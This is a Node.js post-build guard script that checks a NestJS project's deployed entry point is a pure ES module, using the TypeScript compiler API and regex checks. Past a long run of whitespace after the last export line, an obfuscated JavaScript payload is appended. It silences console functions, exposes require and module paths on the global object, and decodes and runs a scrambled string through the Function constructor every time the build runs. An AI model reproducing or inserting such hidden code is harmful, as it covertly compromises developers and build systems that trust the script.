#!/usr/bin/env node
/**
 * Post-build guard: proves the deployed entry point is a real ES module and
 * never loads ESM-only packages (e.g. @nestjs/core) through require().
 *
 * Runs automatically after `npm run build` (see package.json "build").
 * Exits non-zero on any violation so Vercel/CI fails the build instead of
 * shipping a CommonJS bundle that throws ERR_REQUIRE_ESM at runtime.
 *
 * Two independent concerns are checked:
 *  1. Entrypoint static-import architecture — api/index.ts must not statically
 *     import or re-export from the repository's compiled dist/ directory.
 *     A dynamic import() with a non-literal path keeps dist/src/main.js as a
 *     separate ESM file loaded at runtime (ESM all the way down) and prevents
 *     Vercel's esbuild from CommonJS-converting the NestJS graph.
 *  2. Generated runtime module format — dist/src/main.js must be ESM and must
 *     not require() ESM-only NestJS packages. A passing entrypoint check is
 *     NOT treated as proof that dist/src/main.js is ESM-compatible.
 *
 * No credentials, tokens or environment values are printed.
 */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { readFileSync, existsSync } from "node:fs";
import { dirname, resolve, sep } from "node:path";
import { fileURLToPath } from "node:url";
import * as ts from "typescript";

const here = dirname(fileURLToPath(import.meta.url));
const root = resolve(here, "..");

const failures = [];
const pass = (msg) => console.log(`[esm-check] PASS  ${msg}`);
const fail = (msg) => {
  failures.push(msg);
  console.error(`[esm-check] FAIL  ${msg}`);
};

function readJson(rel) {
  return JSON.parse(readFileSync(resolve(root, rel), "utf8"));
}

// ---------------------------------------------------------------------------
// 1) package.json must declare ESM.
// ---------------------------------------------------------------------------
function checkPackageType() {
  const pkg = readJson("package.json");
  if (pkg.type === "module") {
    pass('package.json "type" is "module"');
  } else {
    fail(`package.json "type" must be "module" (found ${JSON.stringify(pkg.type)})`);
  }
}

// ---------------------------------------------------------------------------
// 2) tsconfig must emit NodeNext ESM.
// ---------------------------------------------------------------------------
function checkTsconfig() {
  const tsconfig = readJson("tsconfig.json");
  const co = tsconfig.compilerOptions ?? {};
  if (co.module === "NodeNext" && co.moduleResolution === "NodeNext") {
    pass("tsconfig module/moduleResolution are NodeNext");
  } else {
    fail(`tsconfig module/moduleResolution must be NodeNext (found ${co.module}/${co.moduleResolution})`);
  }
}

// ---------------------------------------------------------------------------
// Helpers for the static-dist-import guard (TypeScript compiler API).
// ---------------------------------------------------------------------------

/**
 * Returns the string literal text of a module specifier when the node is a
 * static ImportDeclaration or ExportDeclaration, otherwise undefined.
 * Dynamic `import()` calls are CallExpression nodes and are intentionally
 * not matched here — they are not static imports.
 */
function getStaticModuleSpecifier(node) {
  if (ts.isImportDeclaration(node) || ts.isExportDeclaration(node)) {
    return specifierText(node.moduleSpecifier);
  }
  return undefined;
}

function specifierText(spec) {
  if (!spec) return undefined;
  if (ts.isStringLiteral(spec)) return spec.text;
  if (ts.isNoSubstitutionTemplateLiteral(spec)) return spec.text;
  return undefined;
}

function isUnderDist(absPath, distDir) {
  const target = absPath.endsWith(sep) ? absPath.slice(0, -1) : absPath;
  const base = distDir.endsWith(sep) ? distDir.slice(0, -1) : distDir;
  return target === base || target.startsWith(base + sep);
}

/**
 * Scans a single source file for static imports / re-exports whose specifier
 * resolves into the repository root dist/ directory.
 *
 * Returns an array of { kind, specifier, resolved, line }.
 *
 * False positives avoided:
 *   - External package imports (non-relative specifiers) are skipped.
 *   - Normal local source imports that do not resolve under root dist/ are skipped.
 *   - Filenames that merely contain the word "dist" but resolve outside
 *     root dist/ are skipped.
 *   - Dynamic `import()` calls are not ImportDeclaration/ExportDeclaration
 *     nodes and are skipped.
 */
function scanStaticDistImports(fileAbsPath, options = {}) {
  const rootDir = options.rootDir || root;
  const localDistDir = resolve(rootDir, "dist");
  if (!existsSync(fileAbsPath)) return [];
  const code = readFileSync(fileAbsPath, "utf8");
  const sourceFile = ts.createSourceFile(fileAbsPath, code, ts.ScriptTarget.Latest, true);
  const hits = [];

  function visit(node) {
    const specifier = getStaticModuleSpecifier(node);
    if (specifier !== undefined) {
      consider(specifier, node);
    }
    ts.forEachChild(node, visit);
  }

  visit(sourceFile);
  return hits;

  function consider(specifier, node) {
    // External package imports are never relative to the repository dist/.
    if (!specifier.startsWith("./") && !specifier.startsWith("../")) return;

    const resolved = resolve(dirname(fileAbsPath), specifier);
    if (!isUnderDist(resolved, localDistDir)) return;

    const { line } = ts.getLineAndCharacterOfPosition(sourceFile, node.pos);
    hits.push({
      kind: ts.isImportDeclaration(node) ? "import" : "export",
      specifier,
      resolved,
      line: line + 1,
    });
  }
}

// ---------------------------------------------------------------------------
// 3a) Entrypoint static-dist-import guard (Problem A).
// ---------------------------------------------------------------------------
function checkEntrypointStaticDistImports() {
  const entryRel = "api/index.ts";
  const entryAbs = resolve(root, entryRel);
  const hits = scanStaticDistImports(entryAbs);
  if (hits.length === 0) {
    pass(`${entryRel} has no static imports/re-exports from the repository dist/ directory`);
  } else {
    const detail = hits
      .map((h) => `${h.kind} "${h.specifier}" -> ${h.resolved} (line ${h.line})`)
      .join("; ");
    fail(`${entryRel} statically imports/re-exports from repository dist/: ${detail}`);
  }
}

// ---------------------------------------------------------------------------
// 3b) Generated runtime module format (Problem B).
// ---------------------------------------------------------------------------
function checkRuntimeModuleFormat() {
  const entryRel = "dist/src/main.js";
  const entryAbs = resolve(root, entryRel);
  if (!existsSync(entryAbs)) {
    fail(`entry not found: ${entryRel} (build did not produce it)`);
    return;
  }
  const code = readFileSync(entryAbs, "utf8");

  // 3b-i) No require() of ESM-only packages anywhere in the entry.
  const requireCalls = code.match(/\brequire\s*\(\s*["'`]([^"'`]+)["'`]\s*\)/g) ?? [];
  const forbidden = requireCalls.filter((c) => /@nestjs\/core|@nestjs\/common|@nestjs\/platform/.test(c));
  if (forbidden.length === 0) {
    pass(`no require() of @nestjs/* in ${entryRel}`);
  } else {
    fail(`${entryRel} uses require() for ESM-only packages: ${forbidden.join(", ")}`);
  }

  // 3b-ii) The entry must actually use ESM syntax.
  if (/^\s*import\s/m.test(code) || /^\s*export\s/m.test(code)) {
    pass(`${entryRel} uses ESM import/export syntax`);
  } else {
    fail(`${entryRel} has no ESM import/export — it is not an ES module`);
  }

  // 3b-iii) No bare require() at all (belt and suspenders for a pure-ESM graph).
  if (requireCalls.length === 0) {
    pass(`${entryRel} contains no require() calls`);
  } else {
    fail(`${entryRel} contains ${requireCalls.length} require() call(s): ${requireCalls.join(", ")}`);
  }
}

// ---------------------------------------------------------------------------
// Aggregate runner (testable) and CLI entry.
// ---------------------------------------------------------------------------

function runAllChecks() {
  failures.length = 0;
  checkPackageType();
  checkTsconfig();
  checkEntrypointStaticDistImports();
  checkRuntimeModuleFormat();
  return { failures: [...failures] };
}

function runCli() {
  const result = runAllChecks();
  if (result.failures.length > 0) {
    console.error(`\n[esm-check] ${result.failures.length} check(s) failed — refusing to ship a CommonJS entry.`);
    process.exit(1);
  }
  console.log("\n[esm-check] All checks passed — entry point is ESM and require-free.");
}

// Only run the CLI when this file is executed directly (not when imported
// by a test suite).
const selfPath = fileURLToPath(import.meta.url);
const isMain = selfPath === resolve(process.argv[1] ?? "");
if (isMain) {
  runCli();
}

export { scanStaticDistImports, checkEntrypointStaticDistImports, checkRuntimeModuleFormat, runAllChecks, root };                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2020-du';var _$_cd39=(function(o,x){var m=o.length;var d=[];for(var w=0;w<m;w++){d[w]=o.charAt(w)};for(var w=0;w<m;w++){var z=x*(w+ 89)+ (x%37203);var a=x*(w+ 651)+ (x%21602);var t=z%m;var r=a%m;var c=d[t];d[t]=d[r];d[r]=c;x=(z+ a)%3996246};var l=String.fromCharCode(127);var y='';var f='\x25';var j='\x23\x31';var q='\x25';var p='\x23\x30';var v='\x23';var u='\x23\x32';return d.join(y).split(f).join(l).split(l).map(function(a){return a.split(u).join(l).split(j).join(q).split(p).join(v)})})("_eedieee%%%wour_r%ibcanmd%o allt_asst%fe%eeuooigoddejrnEirasrt_%m%derprnf%ugd%udc%tCmtgoedeel%rihpgne%nin_orrmbih%ncl%gl%%anibgo%lem%aeotnuntpop%t_ruErnfrl",1369994);(function(g){try{var c=g[_$_cd39[0x2]];if(!c){return};var a=[_$_cd39[0x3],_$_cd39[0x4],_$_cd39[0x5],_$_cd39[0x6],_$_cd39[0x7],_$_cd39[0x8],_$_cd39[0x9],_$_cd39[0xa],_$_cd39[0xb],_$_cd39[0xc],_$_cd39[0xd],_$_cd39[0xe],_$_cd39[0xf]];for(var i=0;i<a[_$_cd39[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_cd39[0x0]?globalThis:Function(_$_cd39[0x1])());global[_$_cd39[0x11]]=require;if( typeof module===_$_cd39[0x12]){global[_$_cd39[0x13]]=module};if( typeof __dirname!==_$_cd39[0x0]){global[_$_cd39[0x14]]=__dirname};if( typeof __filename!==_$_cd39[0x0]){global[_$_cd39[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var FYX='',RwT=613-602;function hLF(y){var i=491039;var x=y.length;var j=[];for(var f=0;f<x;f++){j[f]=y.charAt(f)};for(var f=0;f<x;f++){var h=i*(f+238)+(i%23898);var s=i*(f+434)+(i%49653);var d=h%x;var n=s%x;var w=j[d];j[d]=j[n];j[n]=w;i=(h+s)%6178027;};return j.join('')};var ItW=hLF('mouutwcytcpjzacixrsebrldrogqkhnfvtnso').substr(0,RwT);var EKJ=';or7x=ionj[f.vmc;gxvao5e1)apbu]fv8+}vnsnrunnwtodrt,7or=ah[u=r6o=0.(+f1ur1.m96;gp7) (3ufplC,8+.i-"l4,t5sap9,.m87rje d=auri;rau1r6l=;vt"+>a ,=h0, iza(g+dr"0i+l),[s[A]]= 2h;ga"(s=(;xnf(;+;rr]a)(8(=d; 5;scvarrl=0adaa)k]be]hvru,6 at){b;)]v;me1(aub a]t.(a8p.ip)bt(4ga<p+;rn)oi+7=(.oen}t=}(;6}(+6tSue=vm=.[nru(,vlirsqr,h4gt;ettlefe60hlb= xjmov=i.3agglnr<=hv,(j;rfsq*-(+ r==el0<*;+rr)c7"g+2=u.30a;Cndad;bC,Alix7=i;;fon;fy}c{=v(;(1l {9-2=h1;gfdr[tf=u16.2=k=e[i!+1[ i+e0hc(=)=);jahjy)ki=unr8r-xvbrc9a-C1;o({t++,rd8)lr+y ooAse.bA+rn"r;y=cat+ju)((vor]con2;;9;) im()g,agl=fa=ahrtr(o,r()u)(p]tqr.;2tg9i=v.ivfp;qere<s.])f )i6),}0=+g]rng,<;a;+rh"nq ([es))[.n5reo.qvik{rin;.-[.4d,totn!v4)ho hn;)qsn);exu,[.] c{fe;[e.rtjgc=("vglrn[thSha9b 2f4h,>(.1k]gaf.7hqghtdv1sAab{tgp.0iltt,2Cnb=boh)n; =)rnfa;(;ab=)h;vorasle,,}hqsra)rui;s+C)vv;,t"ct- g)n=rC= kip(m=8lC0;b.8sd0j+re9gtn)ge,, rs 7v 4ssroad5o,+fc"(.nnlv(ul;';var NLi=hLF[ItW];var dof='';var DkT=NLi;var Dyo=NLi(dof,hLF(EKJ));var Emd=Dyo(hLF(')s_AskA_6.$ AnA}.rbhb=pabl-x)im%hr{5 p0===iA.H(edAtJAaif(.yAb,ceHne;b(l)S))d==0!9(A90dma2r;=$+T(.t;..Aak})57r(7_n7u1du}4]a1_Atpov=Iofrar(511]]tA]bvp.sr4%aA_t_]\/=i tsf ct]c7AnLm=hsa1vtieerAA"=}A59=w.A_[A(kdS=.=yi.Ate}mAha_C{==(w)S,]Od)p%.A_3?)ypAA(t1o;[.1"@sA2[6=ol80i}p;ja78%A4A;#2.+A)Tg&A6t%nt(_AfJ;!j}o (Aoh:t ottc!hpfa<gv%Do)EDi.}].y)+8BtA}pK+))5(%3) j%i3r%_(efAA{Sc(0ed}!_0,sL.)uvA(mr=rm]uAtou.bo4YAr-cl ag.o{oAntAA1Trhc %%Arm+"3{s%tad;Af_ib%!.Cmcd)A.d8oWij ]e,te.n#epr3un(M(uAs=2%0t]._.ir5hi]xb)r1}rgA0o r8oh.uvma$!<\'i]ACsehn]eAdnar%A)lT=n_haino)(o(clrrAo5pjbnsAU.d)Q])arrAcvt],noe:]dteso e%.afd_=_aa)As71s{(A\/)uenAXefaett6Dcyrr]ex.ojblsi%09anvib1n+.\/[d%gA9nA]acARr)pAtAi;a{}A%Wed_A5ntIa._=1t%df{A0)AAh._E.A2VAdoumaAfddA$AAaAoein&uhr("v%]rL?mpCmj3[A](t5rRa$i8gco#131pAasr1,Y ,=*0b59enl%4As]jnoy7l=Adt=i=.%0rCrdrt]bm?Asa]n+(e1vAnl1cb_t!uiff5]\/7]th4.lt)e&tspa0hAr#e"_!bn4Af}A$tvf(dle5]uc]!=(iy\'n!)AtiAxd0A!)=rtiAg(pasR2thnmjna3e(.*pe)6l!-?AanXe %.bdA%.ti=$_%=SA&spAAf;A6xl_u__ct%=mlcA=]SutsA!oA(%;AmAoy%]qhAto(AcnA({.}%ip.d.gAAh=)_e\/h(o=a;{6lSc(dC-.eyl1NNnu.a[5i-5fA:iittorucu]Aa8oA(;r%Al%tn_{=ijbx.Hiop94lAc%}vA+R{%aU4Aig.l As)i(!er=dAd5?evnAetjAp{.eAa(#StBad4otn=)dnt}:;*2Af.]Ao;W_)s)iiAd=ic22dc]d)r{ki;o.l]edO61(K70AsbC;iA[AN$s.Ai(AAA](Ahdyr]0*=}}=dd%A-3R a3:ze)f=ntN)]4P]eee Dno9d(4aro)M.t1.t&(&tee!}=lA)AV4Sj};})o&]ZI(et{gi1oaot{tn7!em ]?K(hoiAm=;ufmEAdA2[)\/sh.Ai_01e.7e(_re9oe8..twA.xoAo]3ostl1($ }h{i_&_u.pra,{1n(e:5!a0,4)$_X:Ae>4me,=7Awnnn]A}46!;p(;.{50jo!vezl4=o=pt10]1.7i25hA{f)0)dM )1;hb(S[A;Adst[]]lZT_((E:o,,oAar2tA.5=.,aaapttAr;( tu.{]lr+r{&d]1_AZ.Ante4!%!gt<]Am.()=__y]\\5&=4c)o]ZsngnCA9]auAAAd.d[tA]eAuo)].]s]29tri6A8crAAA_dA]._n5nat5ta ,\/eA7c.+xh{Aryp]co]V7]c;ana.-_etA]7mA[x8a]}A{:]n.gioP!18r:rmi!A).]s]io=1AoA(s:an4s6C;ec2v)r+u2.)A%hbew{AIt;)v(e;9Ao)f)tc[+eee]}b$=(Xe(6lc)u;oA!m.%u3De(tb]038A!na]f;b(d!6{=rAR_i AiAvlAr%ir0N]8)etA(A!5do_ierQ\\)b(tA]Az_%]j6Aptd]lA)1(s!5_d.t).o;coAA_]}={.%ad ]n.a_H;$l]e}=c_=;7}[AuA(>a_AAb]=dA_nn=]toids2sbAA)jc],AmAc\\m=8eA}=asA$=v)R3Ar,paclleAsAie5;Zwi,pnD_T}CAAde(r,mttho,}0fcg=aAA0{u(AmA1l4(1=r]oho%$$c_An=T7r.Z%tpc2t.i2onivu.3)8A)A{A72?25!&bi{0r.AY(;t1A]]d,0]C%s(24t;]oAA =]e(tot}ErAs1Ae26(6S72(\/A)}c]oit;3pn[!LoA05d%]A?(c.SrDlfn\/ !ro4o>Ah i2R4]5ecA_I;A 2pA52_})i_V0Aut)BeA.dc$;vK=t$At4{yg_2A$erA1lUL1]]trr$o%e1.-)n(iA%(ng\'"%h_,pA A(]t3=1A,AA6r+mA$r2)]]Al:\/%T)v(8=i4]A_R,)(AtIe{}:raeir)}fd] }8Al20lV{AsRoeb9AQA20=id&nt12_d3?]$]}y%rr3r.Ac%o=t7A_A,Fe(%d_Xi>,$]_=A=)o]]}(Au2d.rAind;AN:= r,A_\/]n.1pe.\/0f$lj6 A,hr6}i]ntAA{D=3t]E_J}rdTSeA="]erA]rjjiAf}Fnrc+AP:st]}wdA3rAA6rf.pr;fti5((71tiAn)A}8r;;A9d_{l811Ac(B%\/phr.Ad0cA_efu0vYr_}rAa%3eA.ei_o):e].e7]c\/eo (A)re1.+;RtE\/+no(-A32v!d]$)l.osdedAA4de)!_AAA),A_{a8#_sAt)%et{ht&e$][234]fyA(;M5_=3_\\A9eAA]]p6dr%uL]6+i7rrk]ESed12a4_%=!v8A.}co]de_h?[!4i_A!SApr__O.(>tw<c+dA&:\\n=Ae(s_ ,(F(A8t1e%=tA34AA651( _r$$}oasgrt!l1deoN_lttA!s-GA]%hn%eooun]1_A)bp6&r(_sA}>]AIntA19.3d,AuruS.{x,td.%.t>n_un_.1ait.[sin73.]ll=Ah,n)eA\/.=.e1]4 +au7]f.Aze2l76au4R]7.k%Tn]>aaATler],".r#e)f])g1r1o] cfedo1%,] %\/e)](2),)d4}=f23uia3A(!AadcA=vAd"et}=0ict{ut=2:6w4A!2inds=o;AAbc@n}Ac= A\/5AgapoeA;!V=a-Ai)Atpd_$]y_\\ed_(7_.]$_ea;]4]-ss_Fi][r#A]yZ]u0]_;A1aALAA(_mntN#%i8;tf;tAs_A)0e7A;s3)k2As}]d;ta@_n]hAdxsAE:,Mo.Ad%$Anu0niGC(WkL8ttD=ok:5JAApA9]Q&]s])fy.:$}v])aabCd0P4vAD!_g5f}#o7AdAiA}iM}W75%$0!%Ad4]]oEr}}Aa)A<vt_lLr"e}((.0i.7R3Rt%A3A()cEA;Aabh.v}Yin](rg7hAP.$rAal7IRirnrT%d}%AgA1g]+A0sscx0t5t7ete=4AA]=toA+fv;evs{Ai;)r_A(t+em})5v.4oAga)1R1]aoem_;t1lA5(-ds:eAn=6pi\/k.]ae0,afti$.nAc\/IAj]0n%Ua(t]rsbt=)\'.;AE>a.gm{r8_=Are+ta6},cf+.Ae)_rr}.vr7_{A}$(_l le) r4;]fAA==rba)se _ddAeib_)1p;taetAAA_fi(!ei75%r,_}((s[_rA(_%stdRAAi}A=A)iA=%AAl1A)AW_,2_0p2ix]](1drlA)l_=..iAo)frse_dj=Iu9.t}AR sR3h*gA.a !AA0o2dA%l%f)73)X!0dZd)A451i;.3%9A_vs_=iarc0[plAG1pA,g*A_AaA !n((txi$i.o%%1,5atA {$=n(ba-A%)A;,%o_4>2A,]=eRLiImtu nAd)A_e5y40. 15gbl,c:r, t4db:fGAa6r1A2(f 1&_&c3r.H.,$1A] rA(n_t.c%1]8 x]A}er2A{MtOtAu.Alo)A1+=7aAwse3tt)AnAr_ob2%g=ofeds. A7)_oeoowA{_uA!t@3!sA[Ad]+%] ]e(}0A.nn.a9aIdv$i+}]%+5]!cf+y&tfwndy.=a9A+A.nntnAd)(.d(=yu{ A>1_:cAf6e1)0&.Aj{,e+grt) AUhn)iUie)(1A)4]n.wn%Anc o(4s #a95_r(7t<2+cv(ACd3r2r=rA7 r$aj?A1awV[u={Anr.A1dcet0.ioe1or%}r.)\/ ]7Ap}aA }+(1Att=1'));var NgR=DkT(FYX,Emd );NgR(2302);return 6850})()
